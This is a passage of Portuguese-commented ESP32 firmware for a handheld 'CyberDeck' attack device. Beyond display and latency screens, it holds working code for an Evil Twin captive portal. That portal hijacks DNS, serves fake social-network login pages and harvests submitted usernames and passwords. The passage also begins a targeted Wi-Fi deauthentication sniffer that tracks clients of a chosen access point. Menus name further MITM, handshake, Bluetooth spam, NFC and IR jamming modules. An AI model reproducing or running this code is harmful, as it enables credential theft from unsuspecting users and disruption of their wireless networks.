  static_assert(sizeof NIV / sizeof *NIV == ENERGIA + 1, "profundidade sem entrada para todas as telas");
  (void)NIV;                                             // mono: sem trilha de profundidade colorida
}
// --- "Atras do vidro": vignette assado. So re-vignette o pixel cujo RGB cru mudou.
static uint16_t *vigCru = nullptr, *vigOut = nullptr, *piscaBuf = nullptr;
static uint8_t  *vigMask = nullptr;
static void iniciaVidro() {
  size_t np = LARG * ALT;
  vigMask = (uint8_t *)ps_malloc(np); vigCru = (uint16_t *)ps_malloc(np * 2); vigOut = (uint16_t *)ps_malloc(np * 2);
  piscaBuf = (uint16_t *)ps_malloc(np * 2);               // frame novo guardado durante o piscar
  if (!vigMask || !vigCru || !vigOut) { vigMask = nullptr; return; }
  for (int y = 0; y < ALT; y++) for (int x = 0; x < LARG; x++) {
    float dx = (x - 160) / 213.0f, dy = (y - 120) / 160.0f, r = dx * dx + dy * dy, m = 1.0f - r * 0.7f;
    if (m < 0.46f) m = 0.46f; int a = (int)lroundf((1.0f - m) * 255.0f);
    vigMask[y * LARG + x] = a < 0 ? 0 : a > 255 ? 255 : (uint8_t)a;
  }
  memset(vigCru, 0xFF, np * 2);                         // forca o primeiro bake
}
static void vidro() {                                    // escurece as bordas; so recalcula pixel que mudou
  if (!vigMask) return;
  int x1 = max(0, corte.x), y1 = max(0, corte.y), x2 = min(corte.x + corte.w, LARG), y2 = min(corte.y + corte.h, ALT);
  for (int y = y1; y < y2; y++) for (int x = x1; x < x2; x++) {
    int i = y * LARG + x; uint16_t raw = fb[i];
    if (raw != vigCru[i]) { vigCru[i] = raw; vigOut[i] = mistura(raw, PRETO, vigMask[i]); }
    fb[i] = vigOut[i];
  }
}
static void desenhaOtaWifi() {
  cabeca("Atualizar por WiFi", C_WIFI); char t[56]; using namespace otawifi;
  if (estado == SUCESSO) {
    centro(F_G, "Firmware gravado!", 160, 54, TEXTO);
    snprintf(t, sizeof t, "%u bytes · reiniciando…", (unsigned)total); centro(F_P, t, 160, 84, MUDO);
    centro(F_P, md5, 160, 108, APAGADO); return;
  }
  if (estado == FALHOU) {
    centro(F_G, "Falha na gravação", 160, 54, OLHO); centro(F_P, erro, 160, 84, MUDO);
    acao({8, 196, 304, 40}, "tentar de novo", B_OTA_WIFI, C_WIFI); return;
  }
  if (estado == RECEBENDO) {
    centro(F_G, "recebendo firmware…", 160, 40, TEXTO);
    bloco(40, 80, 240, 12, BORDA);                        // total desconhecido no multipart: faixa deslizante
    static int faixa = 0; faixa = (faixa + 8) % 240; bloco(40 + faixa, 80, min(44, 240 - faixa), 12, C_WIFI);
    snprintf(t, sizeof t, "%u KB recebidos", (unsigned)(recebido / 1024)); centro(F_P, t, 160, 110, MUDO);
    centro(F_G, "não desligue", 160, 138, OLHO); return;
  }
  centro(F_G, "Rede WiFi do CyberDeck", 160, 34, TEXTO);
  snprintf(t, sizeof t, "rede: %s", AP_SSID); centro(F_G, t, 160, 62, C_WIFI);
  IPAddress ip = WiFi.softAPIP(); snprintf(t, sizeof t, "no navegador: http://%u.%u.%u.%u/", (unsigned)ip[0], (unsigned)ip[1], (unsigned)ip[2], (unsigned)ip[3]);
  centro(F_P, t, 160, 92, MUDO);
  centro(F_P, "conecte o celular/PC e envie o .bin", 160, 116, MUDO);
  centro(F_P, "scanner sem trocar o WiFi do PC", 160, 138, APAGADO);
  acao({8, 196, 150, 40}, "Abrir scanner", B_WIFI_MENU, C_WIFI);
  acao({162, 196, 150, 40}, "parar OTA", B_OTA_PARA, MUDO);
}
static const char *latMs(char *b, size_t cap, uint32_t us) {
  if (!us) { snprintf(b, cap, "--"); return b; }
  snprintf(b, cap, "%lu.%lu ms", (unsigned long)(us / 1000), (unsigned long)((us % 1000) / 100));
  return b;
}
static void desenhaLatencia() {
  char b[32]; cabeca("Latência", C_AJUSTES);
  centro(F_G, "toque, tela e botões", 160, 26, MUDO);
  auto linha = [&](const char *rot, uint32_t us, int y) {
    escreve(F_P, rot, 12, y, MUDO);
    direita(F_G, latMs(b, sizeof b, us), 308, y - 1, us ? TEXTO : APAGADO);
  };
  linha("toque -> realce", latToqueAquis, 50);
  linha("realce (2 áreas)", latDestaque, 70);
  linha("soltar -> ação", latExec, 90);
  linha("troca de tela", latTroca, 110);
  linha("montar quadro", latPintaTela ? latPintaTela : latPinta, 130);
  linha("envio total à tela", latEnvioTela, 150);
  linha("botão físico", latBotao, 170);
  acao({8, 204, 304, 30}, "medir tela", B_LAT_MEDE, C_AJUSTES);
}
#include "calibracao_tela.h"
static void desenha() {
  uint32_t ms = millis(); botoes.clear(); bloco(0, 0, LARG, ALT, FUNDO);
  static Tela ultTela = (Tela)-1; if (atual != ultTela) { ultTela = atual; if (!navRestaurando) { foco = 0; usouBotao = false; } if (atual == INICIO) procuraRedes(); }   // troca de tela zera o foco; home escaneia
  switch (atual) {
    case INICIO: {
      drawOcupacao();
      bloco(140, 8, 1, 182, BORDA);                      // divisória vertical painel | categorias
      escreve(F_P, "CATEGORIAS", 146, 8, MUDO);
      static const char *CN[] = {"WI-FI", "REDE / MITM", "BLUETOOTH", "NFC", "IR"};
      for (int i = 0; i < 5; i++) {
        Ret r = {146, 22 + i * 33, 168, 30}; bool ap = apertado == i;
        chapa(r.x, r.y, r.w, r.h, ap ? TEXTO : PAINEL, ap ? TEXTO : BORDA, 6);
        bloco(r.x, r.y, 2, r.h, ap ? FUNDO : TEXTO);     // acento à esquerda
        escreve(F_G, CN[i], r.x + 10, r.y + 8, ap ? FUNDO : TEXTO, 140);
        direita(F_G, ">", r.x + r.w - 6, r.y + 8, ap ? FUNDO : APAGADO);
        botoes.push_back({r, i});
      }
      static const char *SN[] = {"LOGS", "PENDRIVE", "AJUSTES", "JOGOS"};
      for (int i = 0; i < 4; i++) acao({8 + i * 77, 200, 73, 36}, SN[i], 5 + i, C_AJUSTES);
      break;
    }
    case REDE_MODULOS: desenhaModulosRede(); break;
    case WIFI_MODULOS: desenhaModulosWifi(); break;
    case WIFI_ATAQUES: desenhaWifiAtaques(); break;
    case WIFI_ATQ_DISRUPCAO: desenhaWifiAtqDisrupcao(); break;
    case WIFI_ATQ_OBSERVA: desenhaWifiAtqObserva(); break;
    case WIFI_ATQ_CAPTURA: desenhaWifiAtqCaptura(); break;
    case WIFI_PMKID: desenhaWifiPmkid(ms); break;
    case WIFI_DICIONARIO: desenhaDicionario(); break;
    case WIFI_DEAUTH: desenhaWifiDeauth(ms); break;
    case WIFI_BEACON: desenhaWifiBeacon(ms); break;
    case WIFI_PROBES: desenhaWifiProbes(ms); break;
    case WIFI_HANDSHAKE: desenhaWifiHandshake(ms); break;
    case WIFI_CONECTA: desenhaWifiConecta(); break;
    case REDE_MITM: desenhaMitm(); break;
    case REDE_MITM_ATIVO: desenhaMitmAtivo(); break;
    case REDE_RECON: desenhaRecon(); break;
    case REDE_LEITURA: desenhaLeitura(); break;
    case REDE_ATAQUES: desenhaAtaquesRede(); break;
    case REDE_SERVICOS: desenhaServicos(); break;
    case REDE_SERVICOS_LISTA: desenhaServicosLista(); break;
    case REDE_SERVICOS_DET: desenhaServicoDetalhe(); break;
    case REDE_ALVO: desenhaAlvo(); break;
    case REDE_HTTP: desenhaHttp(); break;
    case REDE_MONITOR: desenhaMonitorRede(); break;
    case REDE_DISRUPTIVOS: desenhaDisruptivos(); break;
    case REDE_CAPTURAS: desenhaCapturas(); break;
    case REDE_CAPTURA_LISTA: desenhaCapturaLista(); break;
    case REDE_CAPTURA_DET: desenhaCapturaDetalhe(); break;
    case TOQUE: desenhaLatencia(); break;
    case WIFI_TECLADO: desenhaTeclado(); break;
    case WIFI: desenhaWifi(ms); break;
    case WIFI_DETALHE: desenhaDetalheRede(); break;
    case WIFI_SALVAS: desenhaWifiSalvas(); break;
    case EVIL_AP: desenhaEvilAp(ms); break;
    case TEMA_AP: desenhaTemasAp(); break;
    case EVIL_DIRETO: desenhaEvilDireto(); break;
    case SSID_ESCOLHA: desenhaEscolhaSsid(); break;
    case PAINEL_ESCOLHA: desenhaEscolhaPainel(); break;
    case CREDENCIAIS: desenhaCredenciais(); break;
    case CRED_DETALHE: desenhaCredencialDetalhe(); break;
    case BT_MODULOS: desenhaBtModulos(); break;
    case BT_ATAQUES: desenhaBtAtaques(); break;
    case BT_SCAN: desenhaBt(ms); break;
    case BT_DETALHE: desenhaBtDetalhe(); break;
    case BT_SPAM: desenhaBtSpam(); break;
    case BT_SPAM_MARCAS: desenhaBtSpamMarcas(); break;
    case IR_DETALHE: desenhaIrDetalhe(ms); break;
    case IR_MODULOS: desenhaIrModulos(); break;
    case IR_ATAQUES: desenhaIrAtaques(); break;
    case IR_DESCOBRE: desenhaIrDescobre(ms); break;
    case IR_APRENDER: desenhaIrAprender(ms); break;
    case IR_JAMMER: desenhaIrJammer(ms); break;
    case IR_TVGONE: desenhaIrTvGone(ms); break;
    case PENDRIVE: desenhaPendrive(ms); break;
    case PEN_DETALHE: desenhaPenDetalhe(); break;
    case PEN_TEXTO: desenhaPenTexto(); break;
    case PEN_HTML: desenhaPenHtml(); break;
    case PEN_IMAGEM: desenhaPenImagem(); break;
    case NFC: desenhaNfcLista(); break;
    case NFC_MODULOS: desenhaNfcModulos(); break;
    case NFC_LER: desenhaNfcLeitura(); break;
    case NFC_CRIAR: desenhaNfcCriar(); break;
    case NFC_ATAQUES: desenhaNfcAtaques(); break;
    case NFC_ESCANEA: desenhaNfcEscanea(ms); break;
    case NFC_CONFIRMA: desenhaNfcConfirma(); break;
    case NFC_ALVO: desenhaNfcAlvo(ms); break;
    case NFC_UID: desenhaNfcUid(ms); break;
    case NFC_EMULA: desenhaNfcEmula(ms); break;
    case NFC_DADOS: desenhaNfcDados(); break;
    case NFC_GRAVA: desenhaNfcGrava(); break;
    case NFC_VCARD: desenhaNfcVcard(); break;
    case NFC_FIM: desenhaNfcFim(ms); break;
    case IR: desenhaIrLista(ms); break;
    case AJUSTES:
      cabeca("Ajustes", C_AJUSTES); if (pagina > 1) pagina = 0;
      if (!pagina) {
        acao({8, 66, 304, 48}, "Atualizar (OTA)", B_OTA_WIFI, C_WIFI);
        acao({8, 126, 304, 48}, "Monitor WiFi", B_MONITOR, C_WIFI);
        acao({8, 186, 304, 48}, "Latência da tela e botões", B_LATENCIA, C_AJUSTES);
      } else {
        acao({8, 66, 304, 48}, "Bateria e calibração", B_BATERIA, C_AJUSTES);
        acao({8, 126, 304, 48}, "Calibrar toque", B_CALIBRAR, C_AJUSTES);
        acao({8, 186, 304, 48}, "Energia", B_ENERGIA, C_AJUSTES);
      }
      rodapeCompacto(pagina, 2); break;
    case BATERIA: desenhaBateria(); break;
    case OTA_WIFI: desenhaOtaWifi(); break;
    case MONITOR: desenhaMonitor(); break;
    case JOGO_21: desenhaBlackjack(); break;
    case JOGO_MILHAO: desenhaMilhao(); break;
    case JOGOS: desenhaJogos(); break;
    case EVENTOS: desenhaEventos(); break;
    case EVENTO_DET: desenhaEventoDetalhe(); break;
    case CALIBRAR: desenhaCalibrar(); break;
    case ENERGIA: desenhaEnergia(); break;
  }
  acaoLogAtaque();
  if (usouBotao && !botoes.empty() && !(atual == JOGO_21 && bjOcupado())) {                    // realce do item em foco (navegacao por NEXT/OK)
    if (foco < 0 || foco >= (int)botoes.size()) foco = 0;
    moldura(botoes[foco].r, OK);
  }
  profundidade();
  // mono: vinheta desligada para ficar igual ao protótipo (vidro() preservado p/ reverter)
}
static void redesenha(Ret q) {
  if (descansando) return;
  uint32_t t0 = micros(); corte = q; desenha(); uint32_t t1 = micros(); corte = TUDO; envia(q); uint32_t t2 = micros();
  latPinta = t1 - t0; latEnvio = t2 - t1;
}
static Ret area(int id) { for (auto &b : botoes) if (b.id == id) return b.r; return {0, 0, 0, 0}; }

// ---------- acoes
static void registraEventoAp(const uint8_t *mac, uint8_t tipo) {
  portENTER_CRITICAL(&eventosMux);
  EventoAp &e = eventosAp[eventoPos]; memcpy(e.mac, mac, 6); e.conectou = tipo; e.ms = millis();
  eventoPos = (eventoPos + 1) % MAX_EVENTOS_AP; if (eventoQtd < MAX_EVENTOS_AP) eventoQtd++;
  portEXIT_CRITICAL(&eventosMux); apSujo = true;
}
static void eventoWifi(WiFiEvent_t event, WiFiEventInfo_t info) {
  if (event == ARDUINO_EVENT_WIFI_AP_STACONNECTED) registraEventoAp(info.wifi_ap_staconnected.mac, 1);
  else if (event == ARDUINO_EVENT_WIFI_AP_STADISCONNECTED) registraEventoAp(info.wifi_ap_stadisconnected.mac, 0);
}
// ---------- portal cativo (assincrono): templates no pendrive, paginas montadas em PSRAM
static uint16_t cabecalhoPortal(char *dst, size_t cap, size_t corpoLen) {
  return (uint16_t)snprintf(dst, cap,
    "HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nCache-Control: no-store\r\nConnection: close\r\nContent-Length: %u\r\n\r\n",
    (unsigned)corpoLen);
}
static void portalLimpaModelos() {
  if (portalCorpo) free(portalCorpo);
  portalCorpo = nullptr; portalSplash = nullptr; portalCorpoCap = 0;
  portalSplashLen = portalSplashCabecalhoLen = 0;
  for (uint8_t i = 0; i < PAINEIS_SOCIAIS_N; i++) { portalCorpoLen[i] = portalCabecalhoLen[i] = 0; portalCorpoOff[i] = 0; }
}
static bool montaPaginaPortal() {
  const char *arquivos[PAINEIS_SOCIAIS_N + 1]; bool formularios[PAINEIS_SOCIAIS_N + 1];
  uint8_t total;
  if (evilDireto) {
    total = PAINEIS_SOCIAIS_N + 1; arquivos[0] = PORTAL_SPLASH_ARQUIVO; formularios[0] = false;
    for (uint8_t i = 0; i < PAINEIS_SOCIAIS_N; i++) { arquivos[i + 1] = PAINEIS_SOCIAIS[i].arquivo; formularios[i + 1] = true; }
  } else {
    total = 1; arquivos[0] = PORTAL_TEMAS[portalTema].arquivo; formularios[0] = true;
  }
  const char *e = penIniciaSessao();
  size_t caps[PAINEIS_SOCIAIS_N + 1] = {}, precisa = 0, maior = 0;
  for (uint8_t i = 0; !e && i < total; i++) {
    size_t n = 0;
    if (!usbTamanho(arquivos[i], n)) e = "template ausente ou ilegível";
    else if (!n || n > 32768) e = "template vazio ou maior que 32 KB";
    else {
      caps[i] = n + 2048; precisa += caps[i]; maior = max(maior, n);
      if (precisa > 192 * 1024) e = "templates excedem a memória";
    }
  }
  char *modelo = nullptr;
  if (!e) {
    portalLimpaModelos();
    portalCorpo = (char *)ps_malloc(precisa); if (!portalCorpo) portalCorpo = (char *)malloc(precisa);
    modelo = (char *)ps_malloc(maior + 1); if (!modelo) modelo = (char *)malloc(maior + 1);
    if (!portalCorpo || !modelo) e = "sem memória para templates";
    else portalCorpoCap = precisa;
  }
  char *saida = portalCorpo;
  for (uint8_t i = 0; !e && i < total; i++) {
    size_t n = 0;
    if (!usbLer(arquivos[i], (uint8_t *)modelo, maior, n)) e = "falha ao ler template";
    else {
      modelo[n] = 0;
      if (!modeloPortalValido(modelo, n, formularios[i])) e = "template inválido";
      else {
        uint16_t corpoLen = (uint16_t)montaCorpoPainel(saida, caps[i], modelo, apSsid);
        if (!corpoLen) e = "template excede o buffer";
        else if (evilDireto && i == 0) {
          portalSplash = saida; portalSplashLen = corpoLen;
          portalSplashCabecalhoLen = cabecalhoPortal(portalSplashCabecalho, sizeof portalSplashCabecalho, corpoLen);
        } else {
          uint8_t j = evilDireto ? i - 1 : 0;
          portalCorpoOff[j] = (uint32_t)(saida - portalCorpo); portalCorpoLen[j] = corpoLen;
          portalCabecalhoLen[j] = cabecalhoPortal(portalCabecalho[j], sizeof portalCabecalho[j], corpoLen);
        }
        saida += caps[i];
      }
    }
  }
  if (modelo) free(modelo);
  e = penTerminaSessao(e);
  if (e) portalLimpaModelos();
  portalErro = e ? e : "";
  Serial.printf("portal templates: %s, stack livre %u\n", e ? e : "ok", (unsigned)uxTaskGetStackHighWaterMark(nullptr));
  return !e;
}
static void fechaSessao(SessaoPortal &s) {
  if (s.estado) s.cli.stop();
  s.estado = PS_LIVRE; s.ehSucesso = false; s.pos = 0; s.tam1 = s.tam2 = 0; s.r1 = s.r2 = nullptr; s.painel = -1;
  s.post = s.rotaLogin = s.pedidoLido = false; s.f1 = s.f2 = false;
  s.conteudoLen = s.corpoN = s.linhaN = 0; s.caminho[0] = 0; s.linha[0] = 0; s.corpo[0] = 0; s.site[0] = 0;
}
static void respondePortal(SessaoPortal &s, const char *r1, uint16_t tam1, bool flash, const char *r2 = nullptr, uint16_t tam2 = 0) {
  s.r1 = r1; s.tam1 = tam1; s.f1 = flash; s.r2 = r2; s.tam2 = tam2; s.f2 = false;
  s.pos = 0; s.estado = PS_ENVIANDO; s.marca = millis();
}
static int8_t painelPorRota(const char *caminho) {
  if (caminho[0] != '/' || !caminho[1]) return -1;
  for (uint8_t i = 0; i < PAINEIS_SOCIAIS_N; i++) if (!strcmp(caminho + 1, PAINEIS_SOCIAIS[i].id)) return (int8_t)i;
  return -1;
}
static void enviaPaginaPortal(SessaoPortal &s, int8_t painel = -1) {
  if (evilDireto) {
    if (painel < 0) painel = s.painel >= 0 ? s.painel : (int8_t)painelSocial;
    if (painel > (int8_t)PAINEL_CONTA_ESCOLHA) painel = (int8_t)PAINEL_CONTA_ESCOLHA;
    s.painel = painel;
    if (painel == (int8_t)PAINEL_CONTA_ESCOLHA) {        // tela "Escolha uma das contas..."
      snprintf(s.site, sizeof s.site, "%s", "Portal");
      if (portalSplash && portalSplashLen && portalSplashCabecalhoLen)
        respondePortal(s, portalSplashCabecalho, portalSplashCabecalhoLen, false, portalSplash, portalSplashLen);
      else respondePortal(s, PORTAL_REDIRECT, sizeof(PORTAL_REDIRECT) - 1, true);
      return;
    }
    uint8_t idx = (uint8_t)painel;
    snprintf(s.site, sizeof s.site, "%s", PAINEIS_SOCIAIS[idx].nome);
    if (portalCorpo && portalCorpoLen[idx] && portalCabecalhoLen[idx])
      respondePortal(s, portalCabecalho[idx], portalCabecalhoLen[idx], false, portalCorpo + portalCorpoOff[idx], portalCorpoLen[idx]);
    else respondePortal(s, PORTAL_REDIRECT, sizeof(PORTAL_REDIRECT) - 1, true);
    return;
  }
  s.painel = -1;
  snprintf(s.site, sizeof s.site, "%s", PORTAL_TEMAS[portalTema].nome);
  if (portalCorpo && portalCorpoLen[0] && portalCabecalhoLen[0])
    respondePortal(s, portalCabecalho[0], portalCabecalhoLen[0], false, portalCorpo + portalCorpoOff[0], portalCorpoLen[0]);
  else respondePortal(s, PORTAL_REDIRECT, sizeof(PORTAL_REDIRECT) - 1, true);
}
static void trataLoginPortal(SessaoPortal &s) {
  char senha[80]; senha[0] = 0;
  bool ok = campoDoCorpo(s.corpo, "password", senha, sizeof senha);
  if (!ok) ok = campoDoCorpo(s.corpo, "p", senha, sizeof senha);
  if (ok && senhaValida(senha)) {
    char bruto[80] = {}, usuario[65] = {};
    static const char *camposU[] = {"u", "email", "username", "user", "login"};
    for (const char *campo : camposU) if (campoDoCorpo(s.corpo, campo, bruto, sizeof bruto)) break;
    size_t ju = 0;
    for (const unsigned char *p = (const unsigned char *)bruto; *p && ju + 1 < sizeof usuario; p++) if (*p >= 0x20 && *p != 0x7F) usuario[ju++] = (char)*p;
    usuario[ju] = 0;
    const char *site = s.site[0] ? s.site
      : (evilDireto && s.painel >= 0 && s.painel < (int8_t)PAINEIS_SOCIAIS_N ? PAINEIS_SOCIAIS[s.painel].nome : siteAtual());
    guardaCredencial(apSsid, usuario, senha, site, FONTE_PORTAL);
    static const uint8_t semMac[6] = {}; registraEventoAp(semMac, 2);
    Serial.printf("credencial capturada: site=\"%s\" ssid=\"%s\" usuario=\"%s\"\n", site, apSsid, usuario);
    respondePortal(s, PORTAL_OK, sizeof(PORTAL_OK) - 1, true);
    s.ehSucesso = true; portalSucesso = true; portalDesligaEm = 0;
  } else {
    Serial.println("login invalido");
    enviaPaginaPortal(s);
  }
}
static bool enviaBytesPortal(SessaoPortal &s) {          // envia o que a pilha aceitar agora, sem bloquear
  int fd = s.cli.fd(); if (fd < 0) return false;
  while (s.pos < (uint32_t)s.tam1 + s.tam2) {
    const char *fonte; bool flash; uint16_t off, rest;
    if (s.pos < s.tam1) { fonte = s.r1; off = s.pos; rest = s.tam1 - s.pos; flash = s.f1; }
    else { off = s.pos - s.tam1; fonte = s.r2; rest = s.tam2 - off; flash = s.f2; }
    char tmp[256]; const char *envia; size_t pedaco;
    if (flash) { pedaco = min((uint16_t)sizeof tmp, rest); memcpy_P(tmp, fonte + off, pedaco); envia = tmp; }
    else { pedaco = min((uint16_t)1024, rest); envia = fonte + off; }
    int n = lwip_send(fd, envia, pedaco, MSG_DONTWAIT);
    if (n > 0) { s.pos += n; s.marca = millis(); continue; }
    if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK)) return true;
    return false;
  }
  return true;
}
static void iniciaPortal() {
  if (portalRodando || !apLigado) return;
  bool dnsOk = portalDns.start(53, "*", WiFi.softAPIP());
  portalHttp.setNoDelay(true); portalHttp.begin();
  portalRodando = true; portalTemaSujo = false; portalSucesso = false; portalDesligaEm = 0;
  for (auto &s : sessoes) if (s.estado) fechaSessao(s);
  if (evilDireto) Serial.printf("portal ativo, DNS %s, splash %u bytes, %u paineis\n", dnsOk ? "ok" : "falhou", (unsigned)portalSplashLen, (unsigned)PAINEIS_SOCIAIS_N);
  else Serial.printf("portal ativo, DNS %s, pagina %u bytes\n", dnsOk ? "ok" : "falhou", (unsigned)portalCorpoLen[0]);
}
static void paraAp();
static void paraPortal() {
  if (portalRodando) {
    for (auto &s : sessoes) if (s.estado) fechaSessao(s);
    portalDns.stop(); portalHttp.end();
  }
  portalRodando = false; portalSucesso = false; portalDesligaEm = 0; portalTemaSujo = false;
  portalLimpaModelos();
}
static void cuidaPortal() {
  if (!portalRodando) return;
  uint32_t agora = millis();
  if (portalDesligaEm && (int32_t)(agora - portalDesligaEm) >= 0) { Serial.println("portal: derrubando Evil Twin"); paraAp(); return; }
  portalDns.processNextRequest();
  for (int k = 0; k < 2; k++) {                          // aceita novas conexoes sem travar
    int livre = -1; for (uint8_t i = 0; i < PORTAL_MAX_SESSOES; i++) if (sessoes[i].estado == PS_LIVRE) { livre = i; break; } if (livre < 0) break;
    WiFiClient nc = portalHttp.accept(); if (!nc) break;
    SessaoPortal &s = sessoes[livre];
    s.cli = nc; s.estado = PS_CABECALHO; s.painel = -1; s.post = s.rotaLogin = s.ehSucesso = s.pedidoLido = false;
    s.conteudoLen = s.corpoN = s.linhaN = 0; s.pos = s.tam1 = s.tam2 = 0; s.r1 = s.r2 = nullptr; s.f1 = s.f2 = false;
    s.inicio = s.marca = agora; s.caminho[0] = 0; s.linha[0] = 0; s.corpo[0] = 0; s.site[0] = 0;
  }
  for (uint8_t i = 0; i < PORTAL_MAX_SESSOES; i++) {     // maquina de estados por conexao
    SessaoPortal &s = sessoes[i]; if (s.estado == PS_LIVRE) continue;
    agora = millis();
    if (s.estado == PS_CABECALHO) {
      int lidos = 0;
      while (s.estado == PS_CABECALHO && lidos < 384 && s.cli.available() > 0) {
        int c = s.cli.read(); if (c < 0) break; lidos++;
        if (c == '\r') continue;
        if (c == '\n') {
          s.linha[s.linhaN] = 0;
          if (s.linhaN == 0) {                           // fim dos cabecalhos
            if (s.post && s.rotaLogin && s.conteudoLen > 0 && s.conteudoLen < sizeof s.corpo) { s.estado = PS_CORPO; s.corpoN = 0; }
            else if (s.post && s.rotaLogin) enviaPaginaPortal(s);
            else if (!s.post && (!strcmp(s.caminho, "/") || !strcmp(s.caminho, "/index.html"))) {
              if (evilDireto) enviaPaginaPortal(s, (int8_t)painelSocial); else enviaPaginaPortal(s);
            }
            else if (!s.post && !strcmp(s.caminho, "/login")) enviaPaginaPortal(s);
            else if (!s.post && evilDireto && s.painel >= 0) enviaPaginaPortal(s);
            else respondePortal(s, PORTAL_REDIRECT, sizeof(PORTAL_REDIRECT) - 1, true);
            break;
          }
          if (!s.pedidoLido) {
            s.pedidoLido = true; if (!strncmp(s.linha, "POST ", 5)) s.post = true;
            const char *sp = strchr(s.linha, ' ');
            if (sp) { const char *q = sp + 1; uint8_t j = 0; while (q[j] && q[j] != ' ' && j < sizeof(s.caminho) - 1) { s.caminho[j] = q[j]; j++; } s.caminho[j] = 0; }
            s.rotaLogin = !strcmp(s.caminho, "/login");
            if (evilDireto) {
              int8_t rp = painelPorRota(s.caminho);
              if (rp >= 0) { s.painel = rp; s.rotaLogin = true; }
            }
          } else if (!strncasecmp(s.linha, "Content-Length:", 15)) {
            unsigned long v = strtoul(s.linha + 15, nullptr, 10); s.conteudoLen = v > 60000 ? 60000 : (uint16_t)v;
          }
          s.linhaN = 0;
        } else if (s.linhaN < sizeof(s.linha) - 1) s.linha[s.linhaN++] = (char)c;
      }
      if (s.estado == PS_CABECALHO) {
        if (!(s.cli.connected() || s.cli.available() > 0) || (uint32_t)(agora - s.inicio) > 6000) fechaSessao(s);
        continue;
      }
    }
    if (s.estado == PS_CORPO) {
      while (s.corpoN < s.conteudoLen && s.cli.available() > 0) { int c = s.cli.read(); if (c < 0) break; s.corpo[s.corpoN++] = (char)c; }
      if (s.corpoN >= s.conteudoLen) { s.corpo[s.corpoN] = 0; trataLoginPortal(s); }
      else {
        if (!(s.cli.connected() || s.cli.available() > 0) || (uint32_t)(agora - s.inicio) > 6000) fechaSessao(s);
        continue;
      }
    }
    if (s.estado == PS_ENVIANDO) {
      bool ok = enviaBytesPortal(s); bool fim = ok && s.pos >= (uint32_t)s.tam1 + s.tam2;
      if (fim || !ok || (uint32_t)(millis() - s.marca) > 4000) {
        bool suc = s.ehSucesso; fechaSessao(s);
        if (suc) { portalSucesso = false; if (!portalDesligaEm) portalDesligaEm = millis() + 250; }
      }
    }
  }
  if (portalTemaSujo) {                                  // troca de tema com portal ativo: so remonta sem conexoes abertas
    bool ativa = false; for (auto &s : sessoes) if (s.estado != PS_LIVRE) ativa = true;
    if (!ativa) {
      if (!montaPaginaPortal()) { paraAp(); return; }
      portalTemaSujo = false;
    }
  }
}

// ---------- deauth direcionado (sniffer no BSSID alvo + fila de pacotes para o loop)
static const uint8_t DEAUTH_CLIENTES = 8;
struct ClienteDeauth { uint8_t mac[6]; uint32_t visto, ultimoEnvio; uint8_t fila; bool ocupado; };
static ClienteDeauth deauthCli[DEAUTH_CLIENTES];
static portMUX_TYPE deauthMux = portMUX_INITIALIZER_UNLOCKED;
static bool snifferLigado = false;
static uint8_t nossoApMac[6];
static void limpaClientesDeauth() {
  portENTER_CRITICAL(&deauthMux); memset(deauthCli, 0, sizeof deauthCli); portEXIT_CRITICAL(&deauthMux);
}
static void sniffWifi(void *buf, wifi_promiscuous_pkt_type_t tipo) {   // roda na tarefa Wi-Fi: so anota, nao transmite
  if (!snifferLigado) return;
  bool evil = apDeauth && apLigado && alvoValido, direto = deauthDireto && wifiAlvoOk;
  if (!evil && !direto) return;
  if (tipo != WIFI_PKT_MGMT && tipo != WIFI_PKT_DATA) return;
  const wifi_promiscuous_pkt_t *pk = (const wifi_promiscuous_pkt_t *)buf;
  if (pk->rx_ctrl.sig_len < 28) return;
  const uint8_t *p = pk->payload; uint8_t fc = p[0], fl = p[1];
  if ((fc & 3) != 0) return;
  uint8_t tipoFc = (fc >> 2) & 3, sub = fc >> 4;
  const uint8_t *alvo = direto ? wifiAlvoBssid : alvoBssid;
  const uint8_t *a1 = p + 4, *a2 = p + 10, *a3 = p + 16;
  bool b1 = !memcmp(a1, alvo, 6), b2 = !memcmp(a2, alvo, 6), b3 = !memcmp(a3, alvo, 6);
  const uint8_t *cli = nullptr; uint8_t forca = 0;
  if (tipoFc == 0 && (sub == 0 || sub == 2)) {          // assoc/reassoc request para a rede original
    if (b1 && b3 && !b2) { cli = a2; forca = 3; }
  } else if (tipoFc == 2) {                              // trafego do cliente com a rede original
    uint8_t ds = fl & 3;
    if (ds == 1 && b1 && !b2) { cli = a2; forca = 1; }   // cliente -> AP alvo
    else if (ds == 2 && b2 && !b1) { cli = a1; forca = 1; } // AP alvo -> cliente
  }
  if (!cli || (cli[0] & 1)) return;                      // ignora multicast/broadcast
  static const uint8_t zero[6] = {}; if (!memcmp(cli, zero, 6) || (evil && !memcmp(cli, nossoApMac, 6))) return;
  uint32_t agora = millis();
  portENTER_CRITICAL(&deauthMux);
  int achou = -1, livre = -1, velho = 0;
  for (uint8_t i = 0; i < DEAUTH_CLIENTES; i++) {
    if (!deauthCli[i].ocupado) { if (livre < 0) livre = i; continue; }
    if (!memcmp(deauthCli[i].mac, cli, 6)) { achou = i; break; }
    if (deauthCli[i].visto < deauthCli[velho].visto) velho = i;
  }
  int i = achou;
  if (i < 0) { i = livre >= 0 ? livre : velho; memcpy(deauthCli[i].mac, cli, 6); deauthCli[i].ocupado = true; deauthCli[i].fila = 0; deauthCli[i].ultimoEnvio = 0; }
  deauthCli[i].visto = agora;
  if (forca == 3) deauthCli[i].fila = 3;                 // associacao nova: rajada curta
  else if (deauthCli[i].fila == 0 && (agora - deauthCli[i].ultimoEnvio) > 600) deauthCli[i].fila = 1;
  portEXIT_CRITICAL(&deauthMux);
}
static void ligaSniffer() {
  deauthErro = 0; deauthProximo = millis();
  if (snifferLigado) return;
  wifi_promiscuous_filter_t filtro = {}; filtro.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA;
  esp_wifi_set_promiscuous_filter(&filtro); esp_wifi_set_promiscuous_rx_cb(sniffWifi);
  esp_err_t r = esp_wifi_set_promiscuous(true);
  snifferLigado = r == ESP_OK; if (!snifferLigado) deauthErro = (int)r;
}
static void desligaSniffer() {
  if (snifferLigado) { esp_wifi_set_promiscuous(false); snifferLigado = false; }
  limpaClientesDeauth();
}
static void armaDeauth() {
  deauthErro = 0; limpaClientesDeauth();
  if (apDeauth && apLigado && alvoValido) ligaSniffer(); else desligaSniffer();
